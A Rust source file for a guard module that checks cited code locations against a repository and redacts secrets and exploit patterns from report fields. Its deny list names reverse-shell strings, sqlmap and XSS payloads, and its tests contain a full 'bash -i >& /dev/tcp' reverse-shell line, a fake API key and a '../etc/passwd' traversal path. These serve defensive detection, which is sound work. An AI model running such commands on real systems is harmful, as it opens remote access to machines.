use serde::{Deserialize, Serialize};
use std::collections::BTreeMap;
use std::fs;
use std::path::{Component, Path};

#[derive(Debug, Clone, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct CodeLocation {
    pub file: String,
    pub start_line: usize,
    pub end_line: usize,
    pub symbol: String,
    pub snippet: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct FactGuardIssue {
    pub index: usize,
    pub file: String,
    pub code: String,
    pub message: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub suggested_start_line: Option<usize>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub suggested_end_line: Option<usize>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct FactGuardResult {
    pub ok: bool,
    pub checked: usize,
    pub issues: Vec<FactGuardIssue>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct BlockedPatternHit {
    pub field: String,
    pub rule: String,
    pub snippet: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct SecretHit {
    pub field: String,
    pub kind: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ComplianceGuardResult {
    pub ok: bool,
    pub blocked_patterns: Vec<BlockedPatternHit>,
    pub redacted_fields: BTreeMap<String, String>,
    pub secrets_found: Vec<SecretHit>,
}

#[derive(Debug, Clone, Deserialize)]
#[serde(tag = "mode", rename_all = "snake_case")]
pub enum GuardRequest {
    FactCheck {
        #[serde(rename = "repoRoot")]
        repo_root: String,
        locations: Vec<CodeLocation>,
    },
    ComplianceCheck {
        fields: BTreeMap<String, String>,
    },
}

fn is_safe_relative_path(path: &str) -> bool {
    if path.trim().is_empty() {
        return false;
    }
    let p = Path::new(path);
    if p.is_absolute() {
        return false;
    }
    for comp in p.components() {
        if matches!(comp, Component::ParentDir | Component::RootDir | Component::Prefix(_)) {
            return false;
        }
    }
    true
}

fn normalize_ws(text: &str) -> String {
    text.split_whitespace().collect::<Vec<_>>().join(" ")
}

fn is_http_route_label(symbol: &str) -> bool {
    let upper = symbol.trim().to_ascii_uppercase();
    ["GET ", "POST ", "PUT ", "DELETE ", "PATCH ", "HEAD ", "OPTIONS "]
        .iter()
        .any(|p| upper.starts_with(p))
}

fn extract_symbol_token(raw_symbol: &str) -> Option<&str> {
    let trimmed = raw_symbol.trim();
    if trimmed.is_empty() || is_http_route_label(trimmed) {
        return None;
    }
    // Strip trailing parenthetical/Chinese annotations like "show_jobs (JWT 校验)"
    let before_paren = trimmed
        .split(['(', '（'])
        .next()
        .unwrap_or(trimmed)
        .trim();
    let last_word = before_paren.split_whitespace().last().unwrap_or(before_paren);
    let cleaned = last_word
        .trim_end_matches("()")
        .trim_matches(|c: char| matches!(c, '`' | '\'' | '"' | ':' | ','));
    let rightmost = cleaned
        .rsplit("::")
        .next()
        .and_then(|s| s.rsplit('.').next())
        .unwrap_or(cleaned)
        .trim();
    if rightmost.is_empty() {
        None
    } else {
        Some(rightmost)
    }
}

fn line_looks_like_declaration(line: &str, token: &str) -> bool {
    if !line.contains(token) {
        return false;
    }
    let t = line.trim();
    [
        "def ", "async ", "function ", "class ", "fn ", "func ", "const ", "let ", "var ",
        "export ", "public ", "private ", "protected ", "@", "=>", "(",
    ]
    .iter()
    .any(|kw| t.contains(kw))
}

pub fn run_fact_check(repo_root: &str, locations: &[CodeLocation]) -> FactGuardResult {
    let root = Path::new(repo_root);
    let mut issues = Vec::new();

    for (index, loc) in locations.iter().enumerate() {
        if !is_safe_relative_path(&loc.file) {
            issues.push(FactGuardIssue {
                index,
                file: loc.file.clone(),
                code: "unsafe_path".to_string(),
                message: format!("Path must be relative without '..': {}", loc.file),
                suggested_start_line: None,
                suggested_end_line: None,
            });
            continue;
        }

        if loc.start_line == 0 || loc.end_line < loc.start_line {
            issues.push(FactGuardIssue {
                index,
                file: loc.file.clone(),
                code: "invalid_line_range".to_string(),
                message: format!(
                    "Invalid line range {}-{} (must satisfy 1 <= startLine <= endLine)",
                    loc.start_line, loc.end_line
                ),
                suggested_start_line: None,
                suggested_end_line: None,
            });
            continue;
        }

        let full_path = root.join(&loc.file);
        let Ok(content) = fs::read_to_string(&full_path) else {
            issues.push(FactGuardIssue {
                index,
                file: loc.file.clone(),
                code: "file_not_found".to_string(),
                message: format!("File does not exist in repo root: {}", loc.file),
                suggested_start_line: None,
                suggested_end_line: None,
            });
            continue;
        };

        let lines: Vec<&str> = content.lines().collect();
        if loc.end_line > lines.len() {
            issues.push(FactGuardIssue {
                index,
                file: loc.file.clone(),
                code: "line_out_of_bounds".to_string(),
                message: format!(
                    "Line range {}-{} exceeds file length ({} lines)",
                    loc.start_line,
                    loc.end_line,
                    lines.len()
                ),
                suggested_start_line: Some(loc.start_line.min(lines.len().max(1))),
                suggested_end_line: Some(lines.len().max(1)),
            });
            continue;
        }

        let snippet_norm = normalize_ws(&loc.snippet);
        let exact_slice = normalize_ws(&lines[loc.start_line - 1..loc.end_line].join("\n"));

        if !snippet_norm.is_empty() && !exact_slice.contains(&snippet_norm) {
            let span = loc.end_line - loc.start_line + 1;
            let search_start = loc.start_line.saturating_sub(4);
            let search_end = (loc.end_line + 3).min(lines.len());
            let mut suggested: Option<(usize, usize)> = None;
            let first_snippet_line = loc.snippet.lines().find(|l| !l.trim().is_empty()).map(normalize_ws);
            if span <= lines.len() {
                // Prefer the window whose opening line matches the snippet's opening line
                if let Some(ref first_norm) = first_snippet_line {
                    for s in search_start..search_end {
                        let e = (s + span).min(lines.len());
                        if normalize_ws(lines[s]).contains(first_norm) {
                            let win = normalize_ws(&lines[s..e].join("\n"));
                            if win.contains(&snippet_norm) {
                                suggested = Some((s + 1, e));
                                break;
                            }
                        }
                    }
                }
                if suggested.is_none() {
                    for s in search_start..search_end {
                        let e = (s + span).min(lines.len());
                        let win = normalize_ws(&lines[s..e].join("\n"));
                        if win.contains(&snippet_norm) {
                            suggested = Some((s + 1, e));
                            break;
                        }
                    }
                }
            }
            issues.push(FactGuardIssue {
                index,
                file: loc.file.clone(),
                code: "snippet_mismatch".to_string(),
                message: match suggested {
                    Some((s, e)) => format!(
                        "Snippet did not match lines {}-{}; found matching text at lines {}-{}",
                        loc.start_line, loc.end_line, s, e
                    ),
                    None => format!(
                        "Snippet did not match lines {}-{} in {}",
                        loc.start_line, loc.end_line, loc.file
                    ),
                },
                suggested_start_line: suggested.map(|p| p.0),
                suggested_end_line: suggested.map(|p| p.1),
            });
        }

        // Check symbol presence in a local ±3 line window, then fall back to scanning upward for enclosing declaration
        if let Some(sym_token) = extract_symbol_token(&loc.symbol) {
            let ctx_start = loc.start_line.saturating_sub(4);
            let ctx_end = (loc.end_line + 3).min(lines.len());
            let ctx_text = lines[ctx_start..ctx_end].join("\n");
            let found_local = ctx_text.contains(sym_token);
            let found_enclosing = if !found_local {
                let scan_from = loc.start_line.saturating_sub(1);
                let scan_to = loc.start_line.saturating_sub(121);
                (scan_to..scan_from)
                    .rev()
                    .any(|idx| line_looks_like_declaration(lines[idx], sym_token))
            } else {
                false
            };
            if !found_local && !found_enclosing {
                issues.push(FactGuardIssue {
                    index,
                    file: loc.file.clone(),
                    code: "symbol_not_found".to_string(),
                    message: format!(
                        "Symbol '{}' not found near lines {}-{} or enclosing declarations in {}",
                        loc.symbol, loc.start_line, loc.end_line, loc.file
                    ),
                    suggested_start_line: None,
                    suggested_end_line: None,
                });
            }
        }
    }

    FactGuardResult {
        ok: issues.is_empty(),
        checked: locations.len(),
        issues,
    }
}

fn redact_secret_prefix(text: &str, prefix: &str, kind: &str, field: &str, hits: &mut Vec<SecretHit>) -> String {
    let mut out = String::with_capacity(text.len());
    let mut rest = text;
    let mut found = false;
    while let Some(pos) = rest.find(prefix) {
        out.push_str(&rest[..pos]);
        let after = &rest[pos + prefix.len()..];
        let token_len = after
            .chars()
            .take_while(|c| c.is_alphanumeric() || *c == '_' || *c == '-' || *c == '.')
            .map(|c| c.len_utf8())
            .sum::<usize>();
        if token_len >= 12 {
            found = true;
            out.push_str(&format!("[REDACTED:{kind}]"));
            rest = &after[token_len..];
        } else {
            out.push_str(prefix);
            rest = after;
        }
    }
    out.push_str(rest);
    if found {
        hits.push(SecretHit {
            field: field.to_string(),
            kind: kind.to_string(),
        });
    }
    out
}

pub fn run_compliance_check(fields: &BTreeMap<String, String>) -> ComplianceGuardResult {
    let exploit_rules: &[(&str, &str)] = &[
        ("reverse_shell_dev_tcp", "/dev/tcp/"),
        ("reverse_shell_bash", "bash -i >&"),
        ("sqlmap_invocation", "sqlmap -u "),
        ("xss_exploit_tag", "<script>alert("),
        ("curl_exploit_payload", "curl -X POST --data"),
    ];

    let mut blocked_patterns = Vec::new();
    let mut redacted_fields = BTreeMap::new();
    let mut secrets_found = Vec::new();

    for (field, raw) in fields {
        let lower = raw.to_lowercase();
        for (rule, needle) in exploit_rules {
            if let Some(pos) = lower.find(&needle.to_lowercase()) {
                let end = (pos + needle.len() + 24).min(raw.len());
                let start = pos.saturating_sub(8);
                blocked_patterns.push(BlockedPatternHit {
                    field: field.clone(),
                    rule: (*rule).to_string(),
                    snippet: raw[start..end].to_string(),
                });
            }
        }

        let mut cleaned = raw.clone();
        cleaned = redact_secret_prefix(&cleaned, "sk-", "api_key", field, &mut secrets_found);
        cleaned = redact_secret_prefix(&cleaned, "AKIA", "aws_access_key", field, &mut secrets_found);
        if cleaned.contains("BEGIN PRIVATE KEY") {
            secrets_found.push(SecretHit {
                field: field.clone(),
                kind: "private_key".to_string(),
            });
            cleaned = cleaned.replace("BEGIN PRIVATE KEY", "REDACTED:PRIVATE_KEY");
        }
        redacted_fields.insert(field.clone(), cleaned);
    }

    ComplianceGuardResult {
        ok: blocked_patterns.is_empty(),
        blocked_patterns,
        redacted_fields,
        secrets_found,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::time::{SystemTime, UNIX_EPOCH};

    #[test]
    fn fact_guard_validates_and_suggests_shifted_lines() {
        let nanos = SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_nanos();
        let root = std::env::temp_dir().join(format!("shrike-guard-{nanos}"));
        fs::create_dir_all(&root).unwrap();
        fs::write(
            root.join("order.ts"),
            "// header\n// comment\nexport function redeemCoupon(id: string) {\n  return db.update(id);\n}\n",
        )
        .unwrap();

        let ok_res = run_fact_check(
            root.to_str().unwrap(),
            &[CodeLocation {
                file: "order.ts".into(),
                start_line: 3,
                end_line: 4,
                symbol: "redeemCoupon".into(),
                snippet: "export function redeemCoupon(id: string) {\n  return db.update(id);".into(),
            }],
        );
        assert!(ok_res.ok);

        let shifted = run_fact_check(
            root.to_str().unwrap(),
            &[CodeLocation {
                file: "order.ts".into(),
                start_line: 1,
                end_line: 2,
                symbol: "redeemCoupon".into(),
                snippet: "export function redeemCoupon(id: string) {\n  return db.update(id);".into(),
            }],
        );
        assert!(!shifted.ok);
        assert_eq!(shifted.issues[0].code, "snippet_mismatch");
        assert_eq!(shifted.issues[0].suggested_start_line, Some(3));

        let unsafe_path = run_fact_check(
            root.to_str().unwrap(),
            &[CodeLocation {
                file: "../etc/passwd".into(),
                start_line: 1,
                end_line: 1,
                symbol: "root".into(),
                snippet: "root".into(),
            }],
        );
        assert!(!unsafe_path.ok);
        assert_eq!(unsafe_path.issues[0].code, "unsafe_path");

        // Enclosing declaration & parenthetical annotation support (Python)
        let mut py_lines = vec!["def show_jobs(company_id: int):"];
        for _ in 0..20 {
            py_lines.push("    x = 1");
        }
        py_lines.push("    return crud.get_jobs(company_id)");
        fs::write(root.join("main.py"), py_lines.join("\n") + "\n").unwrap();

        let enclosing = run_fact_check(
            root.to_str().unwrap(),
            &[CodeLocation {
                file: "main.py".into(),
                start_line: 22,
                end_line: 22,
                symbol: "show_jobs".into(),
                snippet: "return crud.get_jobs(company_id)".into(),
            }],
        );
        assert!(enclosing.ok, "expected enclosing symbol ok: {:?}", enclosing.issues);

        let annotated = run_fact_check(
            root.to_str().unwrap(),
            &[CodeLocation {
                file: "main.py".into(),
                start_line: 22,
                end_line: 22,
                symbol: "show_jobs (JWT 解码与归属校验)".into(),
                snippet: "return crud.get_jobs(company_id)".into(),
            }],
        );
        assert!(annotated.ok, "expected annotated symbol ok: {:?}", annotated.issues);

        let fabricated = run_fact_check(
            root.to_str().unwrap(),
            &[CodeLocation {
                file: "main.py".into(),
                start_line: 22,
                end_line: 22,
                symbol: "nonexistent_handler".into(),
                snippet: "return crud.get_jobs(company_id)".into(),
            }],
        );
        assert!(!fabricated.ok);
        assert_eq!(fabricated.issues[0].code, "symbol_not_found");

        let _ = fs::remove_dir_all(&root);
    }

    #[test]
    fn compliance_guard_blocks_exploits_and_redacts_secrets() {
        let mut fields = BTreeMap::new();
        fields.insert(
            "rootCause".into(),
            "Leaked token sk-proj1234567890abcdef and exploit bash -i >& /dev/tcp/10.0.0.1/4444".into(),
        );
        let res = run_compliance_check(&fields);
        assert!(!res.ok);
        assert!(res.blocked_patterns.iter().any(|p| p.rule == "reverse_shell_bash"));
        assert!(res.redacted_fields["rootCause"].contains("[REDACTED:api_key]"));
        assert!(!res.redacted_fields["rootCause"].contains("sk-proj1234567890abcdef"));
    }
}
